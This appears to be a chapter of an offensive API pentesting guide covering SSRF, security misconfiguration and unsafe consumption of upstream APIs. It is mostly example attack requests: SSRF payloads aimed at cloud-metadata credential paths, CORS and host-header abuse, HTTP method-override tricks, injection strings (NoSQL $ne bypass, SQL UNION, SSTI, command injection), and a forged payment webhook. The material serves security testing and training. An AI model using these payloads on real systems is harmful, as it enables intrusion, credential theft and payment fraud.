# SSRF (API7), Security Misconfiguration (API8) & Unsafe Consumption (API10)

The three "the server talks to something it shouldn't trust" classes, plus injection
delivered through API bodies. SSRF exploitation proper lives in **`../ssrf`**; CORS in
**`../cors`**; host-header in **`../host-header-attacks`**; the injection sinks in
**`../sqli` `../nosqli` `../ssti` `../command-injection` `../xxe`**. This file is the
API delivery and framing. Legend: `‹…›` · `▸` · `⚑` · `★`.

---

## API7 — Server-Side Request Forgery

The API fetches a resource from a URL the request controls. API surfaces produce SSRF
far more often than classic web apps because "fetch from URL" and webhooks are core
features.

### Where the URL enters

**▸ Explicit URL/import param ★.**
```
POST /api/import {"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/‹role›"}
POST /api/fetch  {"source":"http://localhost:8080/admin"}
POST /api/url-preview {"link":"http://internal-svc:6379/"}
```

**▸ Webhook / callback registration ★.** The server calls your registered URL
server-side — point it inward, then trigger the event.
```
POST /api/webhooks {"callbackUrl":"http://169.254.169.254/latest/meta-data/"}
POST /api/integrations/slack {"endpoint":"http://internal/"}
```
⚑ Callback SSRF is often **blind** — register an internal URL, trigger the event, and
read the *effect* (timing, error text, a follow-up request to your collaborator), or
point at a collaborator first to confirm the server fetches at all.

**▸ Media / document render.** Image/PDF/HTML/SVG/thumbnail processors fetching remote
resources; SVG/XML also opens XXE (→ `../xxe`).
```
POST /api/pdf {"html":"<img src='http://169.254.169.254/latest/meta-data/'>"}
POST /api/avatar {"imageUrl":"http://internal/"}
```

**▸ Indirect / metadata-URL fields.** SSO/OIDC `metadataUrl`, `jku`/`x5u` (→ `../jwt`),
"fetch schema from", `?include=`/`?expand=` that dereferences a URL.

**▸ Upstream base-URL override.** A param/header that redirects the API's own outbound
calls (chains into API10).
```
X-Upstream-Url: http://attacker/        {"apiBase":"http://internal-svc/"}
```

### Exploitation & filter bypass → `../ssrf`

Cloud metadata (AWS `169.254.169.254` incl. IMDSv2 token dance, GCP
`metadata.google.internal` with `Metadata-Flavor: Google`, Azure, DigitalOcean/Alibaba),
internal port scan, protocol smuggling (`gopher://`, `dict://`, `file://`), DNS
rebinding, and the full bypass ladder (decimal/hex/octal IP, `[::]`, `127.0.0.1.nip.io`,
redirect-to-internal, `@`/`#` URL confusion) are all in **`../ssrf`** — bring them here
once you've found the API param that fetches.

---

## API8 — Security Misconfiguration

### CORS ★

```
GET /api/users/me     Origin: https://attacker.test
→ Access-Control-Allow-Origin: https://attacker.test
  Access-Control-Allow-Credentials: true          ← any site now reads authed JSON
```
Test: arbitrary-origin reflection, `null` origin, trailing-dot/sub-string/suffix match
bugs (`attacker-target.com`, `target.com.attacker.com`), and whether credentials are
allowed. Full matrix + exploit page → **`../cors`**.

### Verbose errors & debug surfaces ★

**▸ Trigger a 500** (wrong type, missing/extra field, oversized value, malformed JSON) to
leak framework/version, file paths, SQL, and internal hostnames.
```
POST /api/users {"age":"not-a-number"}      {"id":[]}      {         (truncated JSON)
```
**▸ Debug/management endpoints.** Spring `/actuator/{env,heapdump,mappings,configprops}`,
`/metrics`, Django debug pages, `/__debug__`, Rails `/rails/info`, GraphQL playground in
prod, framework profilers. `/actuator/heapdump` and `/env` frequently hand over secrets
and tokens. Fuller info-leak hunting → **`../recon-info-disclosure`**.

### HTTP method tampering ★

```
PATCH /api/users/42           (verb the handler honors but the authz rule doesn't match)
POST /api/users/42   X-HTTP-Method-Override: DELETE          ?_method=PUT
OPTIONS /api/users/42         (read Allow: to learn the real verb set)
```
Overlaps BFLA (`04`): a verb the client never sends, reaching an unguarded handler.

### Content-type confusion ★

The same route parses different bodies through different code paths — switch the
content-type to reach a weaker parser or dodge a JSON-only allowlist/CSRF check.
```
POST /api/users  Content-Type: application/xml
<?xml version="1.0"?><user><role>admin</role></user>        (→ mass assignment and/or XXE → ../xxe)

POST /api/action Content-Type: application/x-www-form-urlencoded
role=admin&isAdmin=true                                     (form parser, no JSON allowlist)
```
Also: send JSON where form is expected (or vice-versa), duplicate/wrong `Content-Type`,
and `charset` tricks.

### Missing headers / caching / transport

**▸ Cacheable sensitive JSON.** `Cache-Control: public` on PII/token responses → shared
proxy/CDN leak (→ `../web-cache`). **▸ Missing `nosniff`** on user-controlled content →
stored XSS on an API host (→ `../xss` / `../file-upload`). **▸ No HSTS / plaintext**
endpoints. **▸ Directory listing / open buckets** behind the API.

### Host-header & proxy-header trust

```
POST /api/password-reset   Host: attacker.test       →  reset link built with attacker host
GET  /api/admin            X-Forwarded-For: 127.0.0.1  →  "internal IP" allowlist bypass
```
Full technique → **`../host-header-attacks`**.

### Injection delivered through JSON/XML bodies

The bug is the sink; the API part is the *delivery* — content-type, nesting, operators,
and type juggling let payloads reach parsers that string inputs wouldn't.
```
{"username":{"$ne":null},"password":{"$ne":null}}    NoSQL auth bypass → ../nosqli
{"q":"x' UNION SELECT ...--"}                         SQLi → ../sqli
{"name":"{{7*7}}"} / {"tpl":"${7*7}"}                 SSTI → ../ssti
{"host":"x; id"} / {"file":"x|id"}                    command injection → ../command-injection
XML body                                              XXE → ../xxe
```
⚑ API-specific tricks: deeply-nested JSON hides payloads from shallow WAFs; arrays/objects
where scalars are expected cause type-confusion that bypasses validators; and a value
re-serialized into a *second* query downstream is second-order injection (→ `../sqli`).

---

## API10 — Unsafe Consumption of APIs

Your target trusts the APIs it *consumes* (third-party, partner, upstream microservice)
more than user input. Find where you can influence an upstream, then poison it.

**▸ Poison a response you control ★.** The target imports/fetches from a user-specified or
attacker-reachable service — serve back oversized data, injection payloads, unexpected
types, and watch it land in a DB/sink/UI unvalidated.
```
# target: GET https://‹your-service›/profile  →  stores .name, .role unvalidated
respond {"name":"<svg onload=...>","role":"admin","balance":999999}
```

**▸ Upstream redirect → SSRF/lateral ★.** The target blindly follows a `3xx` from the
upstream into internal space.
```
your upstream → 302 Location: http://169.254.169.254/latest/meta-data/   (target follows)
```

**▸ Trust of upstream-asserted data.** Target accepts a provider's claimed status/price/
identity without re-validation — forge the callback the target trusts.
```
POST /webhook/payment {"status":"paid","amount":0,"order":"‹mine›"}     (forge provider → free order)
OIDC id_token {"email_verified":true}  trusted without checking  → ATO (→ ../oauth-saml)
```

**▸ Plaintext / unvalidated-cert upstream channel.** Target calls upstream over HTTP or
skips cert validation → on-path/DNS attacker rewrites the response. Report the trust gap
even when you can't MITM in scope.

> API10 is usually a *chain*: it needs a point where attacker-influenced data flows back
> into the target. Map the target's integrations (webhooks it calls, OAuth userinfo,
> shipping/payment/geo lookups, "import from ‹service›") and test each as an injection
> source, not just the user-facing params.

Next: **`08-exploitation-and-impact.md`**.
